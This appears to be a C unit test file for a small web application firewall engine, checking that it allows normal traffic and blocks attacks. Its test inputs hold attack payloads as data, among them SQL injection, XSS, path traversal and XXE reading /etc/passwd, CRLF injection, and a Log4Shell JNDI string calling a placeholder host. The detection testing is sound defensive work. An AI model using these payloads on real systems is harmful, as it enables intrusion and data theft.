#include "test.h"

#include <stdlib.h>
#include <sys/stat.h>
#include <unistd.h>

#include "engine.h"
#include "util.h"

static struct engine g_engine;
static struct waf_config g_cfg;
static char g_dir[64];
static bool g_ready;

static void setup(void)
{
    if (g_ready)
        return;
    config_defaults(&g_cfg);
    strcpy(g_dir, "/tmp/miniwaf_engine_XXXXXX");
    if (!mkdtemp(g_dir))
        abort();
    str_copy(g_cfg.data_dir, sizeof g_cfg.data_dir, g_dir);
    char err[256];
    if (!engine_init(&g_engine, &g_cfg, err, sizeof err)) {
        fprintf(stderr, "engine_init: %s\n", err);
        abort();
    }
    g_ready = true;
}

/* Parses raw head + body and inspects it. */
static void inspect(const char *raw, struct inspection *out)
{
    setup();
    struct http_limits lim = {g_cfg.max_uri_length, g_cfg.max_header_count, g_cfg.max_header_bytes,
                              g_cfg.max_body_bytes};
    struct http_request req;
    http_request_init(&req);
    int st;
    const char *reason;
    size_t len = strlen(raw);
    enum http_result rc = http_parse_request_head(raw, len, &lim, &req, &st, &reason);
    if (rc != HTTP_OK) {
        fprintf(stderr, "parse failed: %s\n", reason);
        memset(out, 0, sizeof *out);
        http_request_free(&req);
        return;
    }
    if (req.head_len < len) {
        req.body_len = len - req.head_len;
        req.body = str_ndup(raw + req.head_len, req.body_len);
    }
    engine_inspect_request(&g_engine, &req, &g_cfg, out);
    http_request_free(&req);
}

static bool has_rule(const struct inspection *in, int id)
{
    for (size_t i = 0; i < in->nmatches; i++)
        if (in->matches[i].rule_id == id)
            return true;
    return false;
}

#define UA "User-Agent: Mozilla/5.0\r\n"

TEST(engine_allows_normal_traffic)
{
    struct inspection in;
    inspect("GET /products?category=shoes&sort=price_asc&q=O%27Brien+boots HTTP/1.1\r\nHost: shop\r\n" UA
            "Cookie: session=abc123; theme=dark\r\nReferer: https://shop.example/home\r\n\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_ALLOW);
    CHECK_INT(in.nmatches, 0);
    CHECK(in.values_inspected > 5);

    inspect("POST /api/orders HTTP/1.1\r\nHost: shop\r\n" UA "Content-Type: application/json\r\n\r\n"
            "{\"item\":\"Tom & Jerry DVD\",\"note\":\"Please select gift wrap from the options\",\"qty\":2}", &in);
    CHECK_INT(in.verdict, VERDICT_ALLOW);
}

TEST(engine_blocks_sqli_in_query)
{
    struct inspection in;
    inspect("GET /search?q=1%27%20UNION%20SELECT%20password%20FROM%20users-- HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK_INT(in.status, 403);
    CHECK(has_rule(&in, 2001));
    CHECK(in.categories & (1u << CAT_SQLI));
    CHECK(in.anomaly_score >= in.threshold);
    CHECK_STR(in.matches[0].location, "ARGS:q");
}

TEST(engine_inspects_form_json_multipart_and_cookies)
{
    struct inspection in;
    inspect("POST /login HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: application/x-www-form-urlencoded\r\n\r\n"
            "user=admin%27--&password=x", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);

    inspect("POST /api HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: application/json\r\n\r\n"
            "{\"profile\":{\"bio\":\"<img src=x onerror=alert(1)>\"}}", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK(has_rule(&in, 3001));
    CHECK_STR(in.matches[0].location, "BODY_ARGS:profile.bio");

    inspect("POST /upload HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: multipart/form-data; boundary=XyZ\r\n\r\n"
            "--XyZ\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nholiday\r\n"
            "--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n"
            "Content-Type: image/png\r\n\r\n\x89PNG\x01\x02\x03\r\n--XyZ--\r\n", &in);
    CHECK(has_rule(&in, 1108));

    /* uploaded file contents are not treated as parameters (no false positives on scripts/docs) */
    inspect("POST /upload HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: multipart/form-data; boundary=B\r\n\r\n"
            "--B\r\nContent-Disposition: form-data; name=\"doc\"; filename=\"notes.txt\"\r\n\r\n"
            "run: python3 app.py; cat /etc/passwd | grep root\nSELECT a, b FROM t WHERE x = 1\r\n--B--\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_ALLOW);
    /* but a malicious regular form field in the same request is still caught */
    inspect("POST /upload HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: multipart/form-data; boundary=B\r\n\r\n"
            "--B\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\n<svg onload=alert(1)>\r\n--B--\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);

    inspect("GET / HTTP/1.1\r\nHost: a\r\n" UA "Cookie: pref=..%2f..%2f..%2fetc%2fpasswd\r\n\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
}

TEST(engine_protocol_rules)
{
    struct inspection in;
    inspect("TRACE / HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK_INT(in.status, 405);

    inspect("POST / HTTP/1.1\r\nHost: a\r\n" UA "Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK(has_rule(&in, 1002));

    inspect("GET /a/../../../etc/passwd HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK(has_rule(&in, 1102));

    inspect("GET / HTTP/1.1\r\nHost: a\r\nUser-Agent: sqlmap/1.7.2#stable\r\n\r\n", &in);
    CHECK(has_rule(&in, 1201));

    inspect("GET /x?redirect=%0d%0aSet-Cookie:%20admin=1 HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK(has_rule(&in, 1007));

    inspect("POST /xml HTTP/1.1\r\nHost: a\r\n" UA "Content-Type: application/xml\r\n\r\n"
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);
    CHECK(has_rule(&in, 7001));

    inspect("GET /?a=%2527%2520or%25201%253D1-- HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK(has_rule(&in, 1101)); /* double encoding */
    CHECK_INT(in.verdict, VERDICT_BLOCK);

    inspect("GET /x?__proto__[admin]=1 HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK(has_rule(&in, 1104));

    inspect("GET /a HTTP/1.1\r\nHost: a\r\nX-Api-Version: ${jndi:ldap://evil.example/a}\r\n" UA "\r\n", &in);
    CHECK(has_rule(&in, 8001));
    CHECK_INT(in.verdict, VERDICT_BLOCK);
}

TEST(engine_detect_mode_never_blocks)
{
    setup();
    struct waf_config saved = g_cfg;
    g_cfg.mode = WAF_MODE_DETECT;
    struct inspection in;
    inspect("GET /?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_DETECT);
    CHECK_INT(in.status, 0);
    CHECK(in.nmatches > 0);
    g_cfg = saved;
}

TEST(engine_sensitivity_changes_outcome)
{
    setup();
    struct waf_config saved = g_cfg;
    struct inspection in;
    /* a lone medium finding: detected at default sensitivity, blocked when paranoid */
    const char *raw = "GET /?a=1&a=2&x=..%2fstyle.css HTTP/1.1\r\nHost: a\r\n" UA "\r\n";
    g_cfg.sensitivity = 1;
    inspect(raw, &in);
    CHECK_INT(in.verdict, VERDICT_ALLOW);
    g_cfg.sensitivity = 4;
    inspect(raw, &in);
    CHECK(in.nmatches >= 1);
    CHECK(has_rule(&in, 1105)); /* param pollution only runs at level 3+ */
    g_cfg = saved;
}

TEST(engine_rule_toggle_and_exclusions)
{
    setup();
    struct inspection in;
    const char *raw = "GET /cms/edit?content=%3Cb%3E%3Cscript%3Ex()%3C/script%3E HTTP/1.1\r\nHost: a\r\n" UA "\r\n";
    inspect(raw, &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);

    char err[256];
    int id = engine_add_exclusion(&g_engine, 3001, "/cms/", "content", "CMS editor posts HTML", err, sizeof err);
    CHECK(id > 0);
    inspect(raw, &in);
    CHECK(!has_rule(&in, 3001));
    CHECK_INT(in.verdict, VERDICT_ALLOW);

    /* exclusion is scoped: same payload elsewhere is still blocked */
    inspect("GET /blog?content=%3Cscript%3Ex()%3C/script%3E HTTP/1.1\r\nHost: a\r\n" UA "\r\n", &in);
    CHECK_INT(in.verdict, VERDICT_BLOCK);

    CHECK(engine_remove_exclusion(&g_engine, id));
    CHECK(!engine_remove_exclusion(&g_engine, id));
    CHECK(engine_add_exclusion(&g_engine, 0, "", "", "", err, sizeof err) < 0);
    CHECK(engine_add_exclusion(&g_engine, 999999, "/x", "", "", err, sizeof err) < 0);

    CHECK(ruleset_set_enabled(&g_engine.rules, 3001, false));
    inspect(raw, &in);
    CHECK(!has_rule(&in, 3001));
    CHECK(ruleset_set_enabled(&g_engine.rules, 3001, true));
}

TEST(engine_response_inspection)
{
    setup();
    struct inspection in;
    const char *body = "<html>You have an error in your SQL syntax; check the manual near ''' at line 1</html>";
    struct http_response res;
    http_response_init(&res);
    engine_inspect_response(&g_engine, "/item", &res, body, strlen(body), &g_cfg, &in);
    CHECK(has_rule(&in, 9001));
    CHECK_INT(in.verdict, VERDICT_DETECT); /* log-only rules never block */

    const char *clean = "<html><body>Welcome</body></html>";
    engine_inspect_response(&g_engine, "/", &res, clean, strlen(clean), &g_cfg, &in);
    CHECK_INT(in.nmatches, 0);
}
